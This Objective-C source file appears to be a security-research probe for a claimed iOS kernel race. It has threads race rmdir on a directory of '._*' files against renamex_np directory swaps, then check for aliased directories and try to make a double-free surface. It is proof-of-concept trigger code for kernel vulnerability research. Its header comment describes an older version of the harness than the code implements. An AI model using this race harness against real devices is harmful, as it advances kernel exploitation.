// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v5 probe: rmdir(D) orphan-suspend vs renamex swap(D<->E) -------

#ifndef RENAME_SWAP
#define RENAME_SWAP 0x00000002
#endif

#define V5_ORPHANS        16
#define V5_DELAY_COUNT    14
static const int v5_delays_us[V5_DELAY_COUNT] = {
    0, 5, 10, 15, 20, 30, 40, 50, 65, 80, 100, 130, 160, 200
};
#define V5_SECS           25.0
#define V5_DONE_TIMEOUT   2.0

static char g_v5_dirD[PATH_MAX];
static char g_v5_dirE[PATH_MAX];
static char g_v5_dirTmp[PATH_MAX];

static atomic_int g_v5_stop;
static atomic_int g_v5_go;
static atomic_int g_v5_done;
static atomic_int g_v5_delay_us;
static atomic_int g_v5_rc;

static atomic_int g_v5_rm_ok;
static atomic_int g_v5_rm_enotempty;
static atomic_int g_v5_rm_ebusy;
static atomic_int g_v5_rm_enoent;
static atomic_int g_v5_rm_other;
static atomic_int g_v5_sw_ok;
static atomic_int g_v5_sw_enoent;
static atomic_int g_v5_sw_other;

static void v5_reset_sync(void) {
    atomic_store(&g_v5_stop, 0);
    atomic_store(&g_v5_go, 0);
    atomic_store(&g_v5_done, 0);
    atomic_store(&g_v5_delay_us, 0);
    atomic_store(&g_v5_rc, 0);
}

static void v5_reset_epoch_counters(void) {
    atomic_store(&g_v5_rm_ok, 0);
    atomic_store(&g_v5_rm_enotempty, 0);
    atomic_store(&g_v5_rm_ebusy, 0);
    atomic_store(&g_v5_rm_enoent, 0);
    atomic_store(&g_v5_rm_other, 0);
    atomic_store(&g_v5_sw_ok, 0);
    atomic_store(&g_v5_sw_enoent, 0);
    atomic_store(&g_v5_sw_other, 0);
}

static void v5_busy_wait_us(int us) {
    if (us <= 0) return;
    double end = vnl_now() + (double)us / 1e6;
    while (vnl_now() < end) { }
}

static void *v5_rmdir_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v5_go);
        if (g == last) {
            if (atomic_load(&g_v5_stop)) break;
            usleep(30);
            continue;
        }
        last = g;
        int d = atomic_load(&g_v5_delay_us);
        if (d > 0) v5_busy_wait_us(d);
        errno = 0;
        int rr = rmdir(g_v5_dirD);
        int ee = errno;
        if (rr == 0) {
            atomic_fetch_add(&g_v5_rm_ok, 1);
        } else if (ee == ENOTEMPTY) {
            atomic_fetch_add(&g_v5_rm_enotempty, 1);
        } else if (ee == EBUSY) {
            atomic_fetch_add(&g_v5_rm_ebusy, 1);
        } else if (ee == ENOENT) {
            atomic_fetch_add(&g_v5_rm_enoent, 1);
        } else {
            atomic_fetch_add(&g_v5_rm_other, 1);
            atomic_store(&g_v5_rc, ee);
        }
        atomic_fetch_add(&g_v5_done, 1);
    }
    return NULL;
}

static void *v5_swap_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v5_go);
        if (g == last) {
            if (atomic_load(&g_v5_stop)) break;
            usleep(30);
            continue;
        }
        last = g;
        errno = 0;
        int rr = renamex_np(g_v5_dirD, g_v5_dirE, RENAME_SWAP);
        int ee = errno;
        if (rr == 0) {
            atomic_fetch_add(&g_v5_sw_ok, 1);
        } else if (ee == ENOENT) {
            atomic_fetch_add(&g_v5_sw_enoent, 1);
        } else {
            atomic_fetch_add(&g_v5_sw_other, 1);
            atomic_store(&g_v5_rc, ee);
        }
        atomic_fetch_add(&g_v5_done, 1);
    }
    return NULL;
}

static int v5_exists(const char *p, struct stat *st) {
    struct stat tmp;
    int r = stat(p, st ? st : &tmp);
    return r == 0;
}

void ProbeVNLinkRace(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnrace5: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_race5"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    snprintf(g_v5_dirD, sizeof g_v5_dirD, "%s/d", base.UTF8String);
    snprintf(g_v5_dirE, sizeof g_v5_dirE, "%s/e", base.UTF8String);
    snprintf(g_v5_dirTmp, sizeof g_v5_dirTmp, "%s/t", base.UTF8String);

    [[ProbeLog shared] log:@"vnrace5: start (v5) rmdir(D) vs renamex swap(D<->E) overlap inspection"];

    v5_reset_sync();
    v5_reset_epoch_counters();
    pthread_t rth, sth;
    int rs = (pthread_create(&rth, NULL, v5_rmdir_worker, NULL) == 0);
    int ss = (pthread_create(&sth, NULL, v5_swap_worker, NULL) == 0);
    int total = rs + ss;

    int epoch = 0, aborted = 0, stall = 0;
    int c_overlap = 0, c_serial_swap = 0, c_rmdir_first = 0, c_other = 0;
    int c_alias = 0, c_same_ino = 0;
    int d_epochs[V5_DELAY_COUNT] = {0}, d_overlap[V5_DELAY_COUNT] = {0},
        d_serial[V5_DELAY_COUNT] = {0}, d_rmfirst[V5_DELAY_COUNT] = {0};
    int logged_overlap = 0, logged_unexp = 0;
    long tot_rm_ok = 0, tot_rm_eno = 0, tot_rm_ne = 0, tot_rm_eb = 0, tot_rm_ot = 0;
    long tot_sw_ok = 0, tot_sw_eno = 0, tot_sw_ot = 0;
    int post_remD_ok = 0, post_remE_ok = 0, post_remD_err = 0, post_remE_err = 0;
    double t0 = vnl_now(), tlast = t0;

    while (total > 0) {
        double now = vnl_now();
        if (now - t0 >= V5_SECS) break;
        vnl_wipe_orphans(g_v5_dirD, V5_ORPHANS);
        vnl_wipe_orphans(g_v5_dirE, V5_ORPHANS);
        vnl_wipe_orphans(g_v5_dirTmp, 0);
        mkdir(g_v5_dirD, 0700);
        vnl_fill_orphans(g_v5_dirD, V5_ORPHANS);
        mkdir(g_v5_dirE, 0700);
        vnl_fill_orphans(g_v5_dirE, V5_ORPHANS);

        v5_reset_epoch_counters();
        int di = epoch % V5_DELAY_COUNT;
        int delay = v5_delays_us[di];
        atomic_store(&g_v5_delay_us, delay);
        atomic_store(&g_v5_done, 0);
        epoch++;
        double tg = vnl_now();
        atomic_store(&g_v5_go, epoch);
        while (atomic_load(&g_v5_done) < total && (vnl_now() - tg) < V5_DONE_TIMEOUT) usleep(100);
        double dur = (vnl_now() - tg) * 1e6;
        if (atomic_load(&g_v5_done) < total) {
            [[ProbeLog shared] log:@"vnrace5: STALL epoch=%d done=%d/%d delay=%dus after %.1fs",
                epoch, atomic_load(&g_v5_done), total, delay, V5_DONE_TIMEOUT];
            stall = 1; aborted = 1; break;
        }

        int rmo = atomic_load(&g_v5_rm_ok);
        int rmno = atomic_load(&g_v5_rm_enoent);
        int rmne = atomic_load(&g_v5_rm_enotempty);
        int rmeb = atomic_load(&g_v5_rm_ebusy);
        int rmot = atomic_load(&g_v5_rm_other);
        int swok = atomic_load(&g_v5_sw_ok);
        int swno = atomic_load(&g_v5_sw_enoent);
        int swot = atomic_load(&g_v5_sw_other);
        int rcerr = atomic_load(&g_v5_rc);

        tot_rm_ok += rmo; tot_rm_eno += rmno; tot_rm_ne += rmne; tot_rm_eb += rmeb; tot_rm_ot += rmot;
        tot_sw_ok += swok; tot_sw_eno += swno; tot_sw_ot += swot;
        d_epochs[di]++;

        struct stat sD, sE;
        int exD = v5_exists(g_v5_dirD, &sD);
        int exE = v5_exists(g_v5_dirE, &sE);
        int both_exist = exD && exE;

        // Classification:
        //  overlap     : rmdir returned 0, swap returned 0, yet BOTH d and e still exist
        //  serial_swap : swap returned 0, rmdir returned 0, only e exists (rmdir removed
        //                the directory swapped into "d")
        //  rmdir_first : rmdir returned 0, swap failed (ENOENT), d gone, e exists
        if (rmo >= 1 && swok >= 1 && both_exist) {
            c_overlap++; d_overlap[di]++;
            int ino_same = (exD && exE && sD.st_dev == sE.st_dev && sD.st_ino == sE.st_ino);
            if (ino_same) c_same_ino++;
            char pD[PATH_MAX], pE[PATH_MAX];
            snprintf(pD, sizeof pD, "%s/._f000", g_v5_dirD);
            snprintf(pE, sizeof pE, "%s/._f000", g_v5_dirE);
            int fD = (access(pD, F_OK) == 0), fE = (access(pE, F_OK) == 0);

            // Alias test: create a file in each dir, see if it appears in the other
            char a1[PATH_MAX], a2[PATH_MAX], x1[PATH_MAX], x2[PATH_MAX];
            snprintf(a1, sizeof a1, "%s/._aliasD", g_v5_dirD);
            snprintf(a2, sizeof a2, "%s/._aliasE", g_v5_dirE);
            snprintf(x1, sizeof x1, "%s/._aliasD", g_v5_dirE);
            snprintf(x2, sizeof x2, "%s/._aliasE", g_v5_dirD);
            vnl_create(a1, 1);
            vnl_create(a2, 1);
            int alias_DinE = (access(x1, F_OK) == 0) ? 1 : 0;
            int alias_EinD = (access(x2, F_OK) == 0) ? 1 : 0;
            if (alias_DinE || alias_EinD) c_alias++;
            if (alias_DinE || alias_EinD || ino_same) {
                if (logged_overlap < 30) {
                    logged_overlap++;
                    [[ProbeLog shared] log:@"vnrace5: ALIAS epoch=%d delay=%dus same_ino=%d alias_DinE=%d alias_EinD=%d inoD=%llu inoE=%llu nlinkD=%u nlinkE=%u fD=%d fE=%d",
                        epoch, delay, ino_same, alias_DinE, alias_EinD,
                        (unsigned long long)sD.st_ino, (unsigned long long)sE.st_ino,
                        (unsigned)sD.st_nlink, (unsigned)sE.st_nlink, fD, fE];
                }
            } else if (logged_overlap < 20) {
                logged_overlap++;
                [[ProbeLog shared] log:@"vnrace5: OVERLAP epoch=%d delay=%dus rm_ok=%d sw_ok=%d D{ino=%llu,nlink=%u,f000=%d} E{ino=%llu,nlink=%u,f000=%d} alias=0 dur=%.0fus",
                    epoch, delay, rmo, swok,
                    (unsigned long long)sD.st_ino, (unsigned)sD.st_nlink, fD,
                    (unsigned long long)sE.st_ino, (unsigned)sE.st_nlink, fE, dur];
            }

            // Follow-up: create marker files in both, then unlink orphans from both
            // and try to remove both directories.  Any alias/double-free should bite here.
            vnl_create(a1, 1);
            vnl_create(a2, 1);
            unlink(a1); unlink(a2);
            // remove remaining orphans in both dirs
            for (int i = 0; i < V5_ORPHANS; i++) {
                char q[PATH_MAX];
                snprintf(q, sizeof q, "%s/._f%03d", g_v5_dirD, i); unlink(q);
                snprintf(q, sizeof q, "%s/._f%03d", g_v5_dirE, i); unlink(q);
            }
            unlink(a1); unlink(a2);
            errno = 0; int rd = rmdir(g_v5_dirD); int ed = errno;
            errno = 0; int re = rmdir(g_v5_dirE); int ee = errno;
            if (rd == 0) post_remD_ok++; else { post_remD_err++; if (ed != ENOENT && logged_unexp < 30) { logged_unexp++; [[ProbeLog shared] log:@"vnrace5: post-rmdir D err=%d(%s) epoch=%d", ed, strerror(ed), epoch]; } }
            if (re == 0) post_remE_ok++; else { post_remE_err++; if (ee != ENOENT && logged_unexp < 30) { logged_unexp++; [[ProbeLog shared] log:@"vnrace5: post-rmdir E err=%d(%s) epoch=%d", ee, strerror(ee), epoch]; } }
        } else if (rmo >= 1 && swok >= 1 && !both_exist) {
            c_serial_swap++; d_serial[di]++;
        } else if (rmo >= 1 && swok == 0) {
            c_rmdir_first++; d_rmfirst[di]++;
        } else {
            c_other++;
        }

        if ((rmot || swot || rmne || rmeb) && logged_unexp < 30) {
            logged_unexp++;
            [[ProbeLog shared] log:@"vnrace5: UNEXPECTED epoch=%d delay=%dus rm{ok=%d,eno=%d,ne=%d,eb=%d,ot=%d} sw{ok=%d,eno=%d,ot=%d} rc=%d exD=%d exE=%d",
                epoch, delay, rmo, rmno, rmne, rmeb, rmot, swok, swno, swot, rcerr, exD, exE];
        }

        // cleanup anything left (post follow-up already removed dirs on overlap)
        vnl_wipe_orphans(g_v5_dirD, V5_ORPHANS);
        vnl_wipe_orphans(g_v5_dirE, V5_ORPHANS);
        vnl_wipe_orphans(g_v5_dirTmp, 0);

        double tl = vnl_now();
        if (tl - tlast >= 5.0) {
            tlast = tl;
            [[ProbeLog shared] log:@"vnrace5: t=%.0fs epoch=%d overlap=%d serial_swap=%d rmdir_first=%d other=%d alias=%d same_ino=%d tot_rm{ok=%ld,eno=%ld} tot_sw{ok=%ld,eno=%ld} post{remD_ok=%d,remE_ok=%d,errD=%d,errE=%d}",
                tl - t0, epoch, c_overlap, c_serial_swap, c_rmdir_first, c_other,
                c_alias, c_same_ino, tot_rm_ok, tot_rm_eno, tot_sw_ok, tot_sw_eno,
                post_remD_ok, post_remE_ok, post_remD_err, post_remE_err];
        }
    }

    atomic_store(&g_v5_stop, 1);
    if (!aborted && total > 0) {
        if (rs) pthread_join(rth, NULL);
        if (ss) pthread_join(sth, NULL);
    } else if (aborted) {
        [[ProbeLog shared] log:@"vnrace5: stall path - not joining stuck threads"];
    }

    [[ProbeLog shared] log:@"vnrace5: done epochs=%d overlap=%d serial_swap=%d rmdir_first=%d other=%d alias=%d same_ino=%d stalled=%d tot_rm{ok=%ld,eno=%ld,ne=%ld,eb=%ld,ot=%ld} tot_sw{ok=%ld,eno=%ld,ot=%ld} post{remD_ok=%d,remE_ok=%d,errD=%d,errE=%d}",
        epoch, c_overlap, c_serial_swap, c_rmdir_first, c_other, c_alias, c_same_ino, stall,
        tot_rm_ok, tot_rm_eno, tot_rm_ne, tot_rm_eb, tot_rm_ot,
        tot_sw_ok, tot_sw_eno, tot_sw_ot,
        post_remD_ok, post_remE_ok, post_remD_err, post_remE_err];
    for (int i = 0; i < V5_DELAY_COUNT; i++) {
        if (d_epochs[i]) {
            [[ProbeLog shared] log:@"vnrace5: delay=%dus epochs=%d overlap=%d serial_swap=%d rmdir_first=%d",
                v5_delays_us[i], d_epochs[i], d_overlap[i], d_serial[i], d_rmfirst[i]];
        }
    }

    [fm removeItemAtPath:base error:nil];
}
